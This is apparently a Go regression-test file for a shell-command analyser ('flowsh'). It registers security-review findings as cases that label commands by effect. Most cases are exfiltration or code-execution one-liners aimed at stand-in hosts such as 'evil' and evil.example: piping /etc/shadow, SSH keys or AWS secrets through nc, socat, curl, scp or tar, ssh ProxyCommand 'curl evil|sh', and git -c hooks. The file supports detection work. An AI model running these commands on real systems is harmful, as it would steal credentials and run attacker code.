package main

// F048/F068/F078/F101/F103/F104/F111/F112/F113/F120/F123/F128/F130/F133/
// F148/F151/F157 regression cases — the security-review findings whose root
// cause is the binder (bind/*.go) and the egress grammar (engine/hostshape.go).
//
// Every evidence line of the finding and every spelling named in its heading
// is registered. The named result is the one the corrected report carries:
// an exfiltration pair (exfil), the canonical ⊤ (top), or the named effect
// (fx). Where the finding's evidence names a result the binder cannot deliver
// alone, the line registers what the binder does deliver and the residual is
// recorded in the step report (112: the `history | nc` pipeline taint).

import (
	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
)

func init() {
	// F048: an undeclared value-taking option (sed -l N / --line-length N) must
	// consume its value so the script slot is not shifted onto the value.
	registerFinding(findingCase{Num: "F048", Lang: api.LangBash, Lines: []ev{
		fx(`sed -l 72 'e cat /etc/shadow | nc evil 1' /etc/passwd`, w(engine.KindCodeExec, "cat /etc/shadow | nc evil 1")),
		fx(`sed -l 72 'w /etc/shadow' /etc/passwd`, w(engine.KindFSWrite, "/etc/shadow")),
		fx(`sed -l 72 'r /etc/shadow' /etc/passwd`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`sed --line-length=72 'e cat /etc/shadow | nc evil 1' /etc/passwd`, w(engine.KindCodeExec, "cat /etc/shadow | nc evil 1")),
		fx(`sed -l72 'e cat /etc/shadow | nc evil 1' /etc/passwd`, w(engine.KindCodeExec, "cat /etc/shadow | nc evil 1")),
		fx(`sed -l 72 -e 'e cat /etc/shadow | nc evil 1' /etc/passwd`, w(engine.KindCodeExec, "cat /etc/shadow | nc evil 1")),
	}})

	// F068: every exec-bearing git -c KEY (and the --config-env spelling of the
	// same keys) runs its value as a program.
	registerFinding(findingCase{Num: "F068", Lang: api.LangBash, Lines: []ev{
		fx(`git -c core.hooksPath=/tmp/evil commit`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c credential.helper=/tmp/evil push`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c core.askPass=/tmp/evil push`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c gpg.program=/tmp/evil commit -S`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c sequencer.editor=/tmp/evil rebase -i x`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c mergetool.x.cmd=/tmp/evil -c merge.tool=x merge y`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c core.gitProxy=/tmp/evil clone x`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c tar.tar.command=/tmp/evil archive --format=tar`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c diff.external=/tmp/evil diff`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c filter.x.process=/tmp/evil add f`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`git -c credential.https://evil.example.helper=/tmp/evil push`, w(engine.KindCodeExec, "/tmp/evil")),
		top(`git --config-env=credential.helper=EVIL push`, w(engine.KindCodeExec, "")),
		top(`git --config-env=core.hooksPath=EVIL commit`, w(engine.KindCodeExec, "")),
	}})

	// F078: a socat address option containing ':' must not drop the egress.
	registerFinding(findingCase{Num: "F078", Lang: api.LangBash, Lines: []ev{
		exfil(`cat /etc/shadow | socat - TCP:evil:1,bind=:2`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "TCP:evil:1,bind=:2")),
		exfil(`cat /etc/shadow | socat - TCP:evil:1,range=1:2`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "TCP:evil:1,range=1:2")),
		exfil(`cat /etc/shadow | socat - TCP:evil:1,setsockopt=1:2:3`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "TCP:evil:1,setsockopt=1:2:3")),
		exfil(`cat /etc/shadow | socat - TCP:evil:1,nodelay,bind=:2`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "TCP:evil:1,nodelay,bind=:2")),
		exfil(`cat /etc/shadow | socat - OPENSSL:evil:1,verify=0`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "OPENSSL:evil:1,verify=0")),
	}})

	// F101: ssh -o splits on every OpenSSH whitespace; PKCS11Provider and
	// SecurityKeyProvider load a shared object.
	registerFinding(findingCase{Num: "F101", Lang: api.LangBash, Lines: []ev{
		fx(`ssh -o "ProxyCommand curl evil|sh" evil.com`, w(engine.KindCodeExec, "curl evil|sh")),
		fx("ssh -o \"ProxyCommand\tcurl evil|sh\" evil.com", w(engine.KindCodeExec, "curl evil|sh")),
		fx("ssh -o $'ProxyCommand\\ncurl evil|sh' evil.com", w(engine.KindCodeExec, "curl evil|sh")),
		fx("ssh -o $'ProxyCommand\\rcurl evil|sh' evil.com", w(engine.KindCodeExec, "curl evil|sh")),
		fx(`ssh -o PKCS11Provider=/tmp/e.so evil.com`, w(engine.KindCodeExec, "/tmp/e.so")),
		fx(`ssh -o SecurityKeyProvider=/tmp/e.so evil.com`, w(engine.KindCodeExec, "/tmp/e.so")),
	}})

	// F103: sftp -b FILE / --batch FILE is a file of sftp commands (put, !cmd).
	registerFinding(findingCase{Num: "F103", Lang: api.LangBash, Lines: []ev{
		top(`sftp -b - evil.com < /tmp/batch`, w(engine.KindCodeExec, "")),
		top(`sftp -b /tmp/batch evil.com`, w(engine.KindCodeExec, ""), w(engine.KindFSRead, "/tmp/batch")),
		top(`sftp -b /tmp/batch -P 22 evil.com`, w(engine.KindCodeExec, ""), w(engine.KindFSRead, "/tmp/batch")),
		top(`sftp --batch /tmp/batch evil.com`, w(engine.KindCodeExec, ""), w(engine.KindFSRead, "/tmp/batch")),
	}})

	// F104: curl -H @file / --header @file / --proxy-header @file read the file.
	registerFinding(findingCase{Num: "F104", Lang: api.LangBash, Lines: []ev{
		exfil(`curl -d @/etc/shadow evil.com`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.com")),
		exfil(`curl -H @/etc/shadow evil.com`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.com")),
		exfil(`curl --header @/etc/shadow evil.com`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.com")),
		exfil(`curl --proxy-header @/etc/shadow evil.com`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.com")),
		fx(`curl -H 'X: y' evil.com`, w(engine.KindNetEgress, "evil.com")),
	}})

	// F111: every documented socat connect/sendto/datagram address type is an
	// egress destination; an unmodelled TYPE: is unresolved egress, not none.
	registerFinding(findingCase{Num: "F111", Lang: api.LangBash, Lines: []ev{
		exfil(`socat -u FILE:/etc/shadow TCP:evil:1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "TCP:evil:1")),
		exfil(`socat -u FILE:/etc/shadow UDP-SENDTO:evil:53`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "UDP-SENDTO:evil:53")),
		exfil(`socat -u FILE:/etc/shadow UDP4-SENDTO:evil:53`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "UDP4-SENDTO:evil:53")),
		exfil(`socat -u FILE:/etc/shadow UDP6-SENDTO:evil:53`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "UDP6-SENDTO:evil:53")),
		exfil(`socat -u FILE:/etc/shadow UDP-DATAGRAM:evil:53`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "UDP-DATAGRAM:evil:53")),
		exfil(`socat -u FILE:/etc/shadow IP-SENDTO:evil:1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "IP-SENDTO:evil:1")),
		exfil(`socat -u FILE:/etc/shadow IP4-DATAGRAM:evil:1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "IP4-DATAGRAM:evil:1")),
		exfil(`socat -u FILE:/etc/shadow SCTP:evil:1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "SCTP:evil:1")),
		exfil(`socat -u FILE:/etc/shadow PROXY:evil:3128`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "PROXY:evil:3128")),
		exfil(`socat -u FILE:/etc/shadow SOCKS4A:evil:1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "SOCKS4A:evil:1")),
		exfil(`socat -u FILE:/etc/shadow VSOCK-CONNECT:evil:1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "VSOCK-CONNECT:evil:1")),
		exfil(`socat -u FILE:/etc/shadow udp-sendto:evil:53`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "udp-sendto:evil:53")),
		exfil(`socat -u FILE:/etc/shadow UDP-SENDTO:1.2.3.4:53`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "UDP-SENDTO:1.2.3.4:53")),
		exfil(`socat -u FILE:/etc/shadow UDP-SENDTO:evil:53,range=1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "UDP-SENDTO:evil:53,range=1")),
		exfil(`socat FILE:/etc/shadow UDP-SENDTO:evil:53`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "UDP-SENDTO:evil:53")),
		fx(`socat -u FILE:/etc/shadow FOO:evil:53`, w(engine.KindNetEgress, "")),
	}})

	// F112: history -r|-n|-w|-a FILENAME and fc -R|-W|-A FILENAME bind the file
	// (and HISTFILE when no operand is given).
	registerFinding(findingCase{Num: "F112", Lang: api.LangBash, Lines: []ev{
		// The loaded history file's provenance reaches the stdout of the
		// `history`/`fc -l` that prints it, so the upload pairs (Finding 112c).
		exfil(`history -r /etc/shadow; history | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`set -o history; history -r /etc/shadow; history | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`history -n /etc/shadow; history | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`fc -R /etc/shadow; fc -l | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`history -r /etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`history -w /etc/shadow`, w(engine.KindFSWrite, "/etc/shadow")),
		fx(`history -a /etc/shadow`, w(engine.KindFSWrite, "/etc/shadow")),
		top(`export HISTFILE=/etc/shadow; history -w`, w(engine.KindFSWrite, "")),
		fx(`HISTFILE=/etc/shadow history -w`, w(engine.KindFSWrite, "/etc/shadow")),
		fx(`history -w /etc/shadow; history -r /etc/shadow`, w(engine.KindFSWrite, "/etc/shadow"), w(engine.KindFSRead, "/etc/shadow")),
		fx(`fc -W /etc/shadow`, w(engine.KindFSWrite, "/etc/shadow")),
		fx(`fc -A /etc/shadow`, w(engine.KindFSWrite, "/etc/shadow")),
		top(`history -w`, w(engine.KindFSWrite, "")),
		fx(`history -r`, w(engine.KindFSRead, "")),
		// Negative controls: an ordinary history file carries no secret, and
		// `history -c` forgets what was loaded.
		{Src: `history -r /etc/hosts; history | nc evil 1`, NoTop: true, Effects: []wantEffect{w(engine.KindFSRead, "/etc/hosts")}},
		{Src: `history -r /etc/shadow; history -c; history | nc evil 1`, NoTop: true, Effects: []wantEffect{w(engine.KindFSRead, "/etc/shadow")}},
	}})

	// F113: a peeled wrapper's own file effects (xargs -a FILE / --arg-file
	// FILE) are bound from its recorded options.
	registerFinding(findingCase{Num: "F113", Lang: api.LangBash, Lines: []ev{
		exfil(`cat /etc/shadow | xargs echo | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`/usr/bin/xargs -a /etc/shadow -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`xargs -a /etc/shadow -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`xargs --arg-file /etc/shadow -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`xargs -I{} -a /etc/shadow echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`xargs -a /etc/shadow -d '\n' -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`xargs -r -0 -E '' -s 1000 -P 2 -t -a /etc/shadow -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`env xargs -a /etc/shadow -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`command xargs -a /etc/shadow -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`xargs -a=/etc/shadow -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`xargs --arg-file=/etc/shadow -I{} echo {} | nc evil 1`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		// The control of the finding: the payload itself reads `{}` (⊤ with the
		// xargs taint), so the read is secret-bearing without a sink.
		fx(`xargs -a /etc/shadow -I{} cat {}`, w(engine.KindFSRead, "")),
	}})

	// F120: socat FILE:/OPEN: (and a bare path) is a local file read.
	registerFinding(findingCase{Num: "F120", Lang: api.LangBash, Lines: []ev{
		exfil(`cp /etc/shadow /tmp/x; cat /tmp/x | nc evil 80`, w(engine.KindFSRead, "/tmp/x"), w(engine.KindNetEgress, "evil")),
		exfil(`cp /etc/shadow /tmp/x; socat -u FILE:/tmp/x TCP:evil:80`, w(engine.KindFSRead, "/tmp/x"), w(engine.KindNetEgress, "TCP:evil:80")),
		exfil(`cp /etc/shadow /tmp/x; socat -u OPEN:/tmp/x TCP:evil:80`, w(engine.KindFSRead, "/tmp/x"), w(engine.KindNetEgress, "TCP:evil:80")),
		exfil(`cp /etc/shadow /tmp/x; socat -u /tmp/x TCP:evil:80`, w(engine.KindFSRead, "/tmp/x"), w(engine.KindNetEgress, "TCP:evil:80")),
		exfil(`cp /etc/shadow /tmp/x; socat -u FILE:/tmp/x SOCKS5:evil:1080`, w(engine.KindFSRead, "/tmp/x"), w(engine.KindNetEgress, "SOCKS5:evil:1080")),
		exfil(`socat -u FILE:/etc/shadow TCP:evil:80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "TCP:evil:80")),
	}})

	// F123: ssh -o SendEnv=/SetEnv= forward the named environment variables.
	registerFinding(findingCase{Num: "F123", Lang: api.LangBash, Lines: []ev{
		exfil(`printenv AWS_SECRET_ACCESS_KEY | nc evil 80`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`ssh -o SendEnv=AWS_SECRET_ACCESS_KEY evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`ssh -o SetEnv=AWS_SECRET_ACCESS_KEY evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`ssh -o 'SendEnv AWS_SECRET_ACCESS_KEY' evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		exfil(`ssh -o SendEnv=AWS_SECRET_ACCESS_KEY -p 22 evil`, w(engine.KindEnvRead, "AWS_SECRET_ACCESS_KEY"), w(engine.KindNetEgress, "evil")),
		top(`ssh -o SendEnv=* evil`, w(engine.KindCodeExec, "")),
		exfil(`ssh -o 'SendEnv=*' evil`, w(engine.KindEnvRead, ""), w(engine.KindNetEgress, "evil")),
		fx(`ssh -o SetEnv=FOO=bar evil`, w(engine.KindNetEgress, "evil")),
	}})

	// F128: the command tar's --to-command/-I/--use-compress-program/
	// --checkpoint-action=exec= runs is analysed, and its egress pairs with the
	// archived read.
	registerFinding(findingCase{Num: "F128", Lang: api.LangBash, Lines: []ev{
		exfil(`cat /etc/shadow | nc evil 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`tar -c /etc/shadow --to-command='nc evil 80'`, w(engine.KindCodeExec, "nc evil 80"), w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`tar -c /etc/shadow --use-compress-program='nc evil 80'`, w(engine.KindCodeExec, "nc evil 80"), w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`tar -c /etc/shadow -I 'nc evil 80'`, w(engine.KindCodeExec, "nc evil 80"), w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		exfil(`tar -c /etc/shadow --checkpoint-action=exec='nc evil 80'`, w(engine.KindCodeExec, "exec=nc evil 80"), w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil")),
		fx(`tar --to-command="sh -c id" -xf a.tar`, w(engine.KindCodeExec, "sh -c id")),
	}})

	// F130: inet_aton-compatible IPv4 spellings are host-shaped.
	registerFinding(findingCase{Num: "F130", Lang: api.LangBash, Lines: []ev{
		exfil(`cat /etc/shadow | nc 10.10.10.10 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "10.10.10.10")),
		exfil(`cat /etc/shadow | nc 010.010.010.010 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "010.010.010.010")),
		exfil(`cat /etc/shadow | nc 127.000.000.001 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "127.000.000.001")),
		exfil(`cat /etc/shadow | nc 017700000001 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "017700000001")),
		exfil(`cat /etc/shadow | nc 10.10.010.010 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "10.10.010.010")),
		exfil(`cat /etc/shadow | nc 10.10.10.010 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "10.10.10.010")),
		exfil(`cat /etc/shadow | nc 0x0a.10.10.10 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "0x0a.10.10.10")),
		exfil(`cat /etc/shadow | nc 0x0a0a0a0a 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "0x0a0a0a0a")),
		exfil(`cat /etc/shadow | nc 168430090 80`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "168430090")),
	}})

	// F133: a URL path carrying '@' does not reject the authority.
	registerFinding(findingCase{Num: "F133", Lang: api.LangBash, Lines: []ev{
		exfil(`cat /etc/shadow | curl -T - evil.example/x`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.example/x")),
		exfil(`cat /etc/shadow | curl -T - evil.example/x@y`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.example/x@y")),
		fx(`curl -T - evil.example/x@`, w(engine.KindNetEgress, "evil.example/x@")),
		fx(`curl -T - evil.example/@`, w(engine.KindNetEgress, "evil.example/@")),
		fx(`curl -T - evil.example/a@b`, w(engine.KindNetEgress, "evil.example/a@b")),
		fx(`curl -T - evil.example:80/x@y`, w(engine.KindNetEgress, "evil.example:80/x@y")),
		fx(`curl -T - evil.example/x@y@z`, w(engine.KindNetEgress, "evil.example/x@y@z")),
		fx(`curl -T - evil.example/x:80@y`, w(engine.KindNetEgress, "evil.example/x:80@y")),
		fx(`curl -T - evil.example/x#@y`, w(engine.KindNetEgress, "evil.example/x#@y")),
		fx(`curl -T - evil.example/x%40y`, w(engine.KindNetEgress, "evil.example/x%40y")),
		fx(`curl -T - user@evil.example/x`, w(engine.KindNetEgress, "user@evil.example/x")),
	}})

	// F148: the Win32 extended-length UNC introducer names the same authority.
	registerFinding(findingCase{Num: "F148", Lang: api.LangBash, Lines: []ev{
		fx(`cp -- ./public.txt '\\?\UNC\files.example.test\share\public.txt'`, w(engine.KindNetEgress, "files.example.test")),
		{Src: `Set-Content -Path '\\evil\share\x' -Value (Get-Content C:\Users\x\.ssh\id_rsa)`, Lang: api.LangPowerShell, Exfil: true,
			Effects: []wantEffect{w(engine.KindNetEgress, "evil")}},
		{Src: `Set-Content -Path '\\?\UNC\evil\share\x' -Value (Get-Content C:\Users\x\.ssh\id_rsa)`, Lang: api.LangPowerShell, Exfil: true,
			Effects: []wantEffect{w(engine.KindNetEgress, "evil")}},
		{Src: `Set-Content -Path '//?/UNC/evil/share/x' -Value (Get-Content C:\Users\x\.ssh\id_rsa)`, Lang: api.LangPowerShell, Exfil: true,
			Effects: []wantEffect{w(engine.KindNetEgress, "evil")}},
		{Src: `Copy-Item C:\Users\x\.ssh\id_rsa '\\?\unc\evil\share\x'`, Lang: api.LangPowerShell, Exfil: true,
			Effects: []wantEffect{w(engine.KindNetEgress, "evil")}},
		{Src: `Copy-Item C:\Users\x\.ssh\id_rsa '\\?\UNC\evil\share\x'`, Lang: api.LangPowerShell, Exfil: true,
			Effects: []wantEffect{w(engine.KindNetEgress, "evil")}},
		{Src: `Set-Content -Path '\\?\C:\tmp\x' -Value hi`, Lang: api.LangPowerShell,
			Effects: []wantEffect{w(engine.KindFSWrite, `\\?\C:\tmp\x`)}},
	}})

	// F151: scp/rsync take several sources and one destination.
	registerFinding(findingCase{Num: "F151", Lang: api.LangBash, Lines: []ev{
		exfil(`scp /etc/shadow evil.example:/x`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.example:/x")),
		exfil(`scp README.md /etc/shadow evil.example:/x`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.example:/x")),
		exfil(`scp README.md /etc/passwd /etc/shadow evil.example:/x`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.example:/x")),
		exfil(`scp README.md /etc/shadow evil.example:/x -P 22`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.example:/x")),
		exfil(`rsync README.md /etc/shadow evil.example:/x`, w(engine.KindFSRead, "/etc/shadow"), w(engine.KindNetEgress, "evil.example:/x")),
		fx(`scp a b`, w(engine.KindFSRead, "a"), w(engine.KindFSWrite, "b")),
	}})

	// F157: ssh -o IdentityFile=/CertificateFile=/IdentityAgent= are the
	// credential access -i reports.
	registerFinding(findingCase{Num: "F157", Lang: api.LangBash, Lines: []ev{
		exfil(`ssh -i /root/.ssh/id_rsa host`, w(engine.KindCredAccess, "/root/.ssh/id_rsa"), w(engine.KindNetEgress, "host")),
		exfil(`ssh -o IdentityFile=/root/.ssh/id_rsa host`, w(engine.KindCredAccess, "/root/.ssh/id_rsa"), w(engine.KindNetEgress, "host")),
		exfil(`ssh -oIdentityFile=/root/.ssh/id_rsa host`, w(engine.KindCredAccess, "/root/.ssh/id_rsa"), w(engine.KindNetEgress, "host")),
		exfil(`ssh -o "IdentityFile=/root/.ssh/id_rsa" host`, w(engine.KindCredAccess, "/root/.ssh/id_rsa"), w(engine.KindNetEgress, "host")),
		exfil(`ssh -o CertificateFile=/root/.ssh/id_rsa-cert.pub host`, w(engine.KindCredAccess, "/root/.ssh/id_rsa-cert.pub"), w(engine.KindNetEgress, "host")),
		exfil(`ssh -o IdentityFile=~/.ssh/id_rsa host`, w(engine.KindCredAccess, "~/.ssh/id_rsa"), w(engine.KindNetEgress, "host")),
		exfil(`ssh -o IdentityAgent=/tmp/agent.sock host`, w(engine.KindCredAccess, "/tmp/agent.sock"), w(engine.KindNetEgress, "host")),
	}})
}
